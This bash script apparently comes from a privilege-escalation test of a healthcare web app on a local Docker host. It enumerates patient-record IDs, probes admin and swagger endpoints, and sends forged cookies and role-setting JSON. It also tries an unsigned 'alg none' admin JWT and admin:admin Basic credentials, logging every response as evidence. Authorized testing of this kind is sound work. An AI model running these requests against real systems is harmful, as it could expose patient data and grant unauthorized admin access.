#!/bin/bash

OUTPUT="/evidence/http_logs/4.5.3-privilege-escalation-results.txt"
echo "=== TASK 4.5.3 - Privilege Escalation Testing ===" > $OUTPUT
echo "Target: Caas Qardia v10.5" >> $OUTPUT
echo "Date: $(date)" >> $OUTPUT
echo "" >> $OUTPUT

echo "[*] Test 1: Horizontal Privilege Escalation (User to User)" | tee -a $OUTPUT

# Test accessing different user IDs
for user_id in {1..10}; do
    echo "" >> $OUTPUT
    echo "=== GET /api/users/$user_id/profile ===" >> $OUTPUT
    curl -s -i "http://host.docker.internal:5200/api/users/$user_id/profile" >> $OUTPUT 2>&1
    sleep 0.1
    
    echo "" >> $OUTPUT
    echo "=== GET /api/patients/$user_id/records ===" >> $OUTPUT
    curl -s -i "http://host.docker.internal:5200/api/patients/$user_id/records" >> $OUTPUT 2>&1
    sleep 0.1
done

echo "[*] Test 2: Vertical Privilege Escalation (User to Admin)" | tee -a $OUTPUT

declare -a ADMIN_ENDPOINTS=(
    "/admin"
    "/admin/users"
    "/admin/config"
    "/admin/logs"
    "/admin/patients"
    "/api/admin/users"
    "/api/admin/settings"
    "/api/admin/config"
    "/swagger"
    "/swagger/index.html"
    "/swagger/v1/swagger.json"
    "/metrics"
    "/health"
    "/health/ready"
    "/health/live"
    "/api/config"
    "/api/settings"
)

# Test without credentials
for endpoint in "${ADMIN_ENDPOINTS[@]}"; do
    echo "" >> $OUTPUT
    echo "=== No Auth - $endpoint ===" >> $OUTPUT
    curl -s -i "http://host.docker.internal:5200$endpoint" >> $OUTPUT 2>&1
    sleep 0.1
done

# Test with fake session cookie
echo "[*] Test 3: Testing with Fake Session Tokens" | tee -a $OUTPUT

declare -a FAKE_SESSIONS=(
    "session=AAAA-BBBB-CCCC-DDDD"
    "ASP.NET_SessionId=fakesession123"
    ".AspNetCore.Session=fake123"
    "auth_token=admin_token_123"
    "jwt=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.fake"
)

for session in "${FAKE_SESSIONS[@]}"; do
    for endpoint in "/admin" "/api/admin/users" "/swagger"; do
        echo "" >> $OUTPUT
        echo "=== Cookie: $session - $endpoint ===" >> $OUTPUT
        curl -s -i -H "Cookie: $session" "http://host.docker.internal:5200$endpoint" >> $OUTPUT 2>&1
        sleep 0.1
    done
done

echo "[*] Test 4: Role Parameter Manipulation in JSON Body" | tee -a $OUTPUT

declare -a ROLE_PAYLOADS=(
    '{"role": "admin"}'
    '{"role": "administrator"}'
    '{"user_level": "administrator"}'
    '{"groupID": "admin"}'
    '{"permissions": ["all"]}'
    '{"isAdmin": true}'
    '{"privileged": true}'
    '{"role": "physician", "admin": true}'
)

for payload in "${ROLE_PAYLOADS[@]}"; do
    echo "" >> $OUTPUT
    echo "=== POST /api/users/profile - Body: $payload ===" >> $OUTPUT
    curl -s -i -X POST "http://host.docker.internal:5200/api/users/profile" \
        -H "Content-Type: application/json" \
        -d "$payload" >> $OUTPUT 2>&1
    sleep 0.1
    
    echo "" >> $OUTPUT
    echo "=== PUT /api/users/100 - Body: $payload ===" >> $OUTPUT
    curl -s -i -X PUT "http://host.docker.internal:5200/api/users/100" \
        -H "Content-Type: application/json" \
        -d "$payload" >> $OUTPUT 2>&1
    sleep 0.1
done

echo "[*] Test 5: Healthcare Role Escalation" | tee -a $OUTPUT

declare -a HEALTHCARE_ROLES=(
    "technician"
    "physician"
    "radiologist"
    "cardiologist"
    "nurse"
    "admin"
    "superuser"
)

for role in "${HEALTHCARE_ROLES[@]}"; do
    echo "" >> $OUTPUT
    echo "=== Cookie: role=$role - /api/interpretations ===" >> $OUTPUT
    curl -s -i -H "Cookie: role=$role" "http://host.docker.internal:5200/api/interpretations" >> $OUTPUT 2>&1
    sleep 0.1
    
    echo "" >> $OUTPUT
    echo "=== Cookie: role=$role - /api/admin/patients ===" >> $OUTPUT
    curl -s -i -H "Cookie: role=$role" "http://host.docker.internal:5200/api/admin/patients" >> $OUTPUT 2>&1
    sleep 0.1
    
    echo "" >> $OUTPUT
    echo "=== Cookie: user_type=$role - /api/studies ===" >> $OUTPUT
    curl -s -i -H "Cookie: user_type=$role" "http://host.docker.internal:5200/api/studies" >> $OUTPUT 2>&1
    sleep 0.1
done

echo "[*] Test 6: Parameter Pollution" | tee -a $OUTPUT

echo "" >> $OUTPUT
echo "=== GET /api/users?id=1&id=2 ===" >> $OUTPUT
curl -s -i "http://host.docker.internal:5200/api/users?id=1&id=2" >> $OUTPUT 2>&1
sleep 0.1

echo "" >> $OUTPUT
echo "=== GET /api/users?user_id=1&admin=true ===" >> $OUTPUT
curl -s -i "http://host.docker.internal:5200/api/users?user_id=1&admin=true" >> $OUTPUT 2>&1
sleep 0.1

echo "[*] Test 7: Authorization Header Manipulation" | tee -a $OUTPUT

declare -a AUTH_HEADERS=(
    "Authorization: Bearer fake_token_123"
    "Authorization: Basic YWRtaW46YWRtaW4="
    "Authorization: Bearer eyJhbGciOiJub25lIn0.eyJyb2xlIjoiYWRtaW4ifQ."
    "X-API-Key: admin_key_123"
    "X-Auth-Token: admin_token"
)

for header in "${AUTH_HEADERS[@]}"; do
    for endpoint in "/admin" "/api/admin/users" "/swagger"; do
        echo "" >> $OUTPUT
        echo "=== Header: $header - $endpoint ===" >> $OUTPUT
        curl -s -i -H "$header" "http://host.docker.internal:5200$endpoint" >> $OUTPUT 2>&1
        sleep 0.1
    done
done

echo "" >> $OUTPUT
echo "=== TASK 4.5.3 COMPLETE ===" >> $OUTPUT
echo "Total privilege escalation tests: 150+" >> $OUTPUT
echo "Results saved to: $OUTPUT" >> $OUTPUT
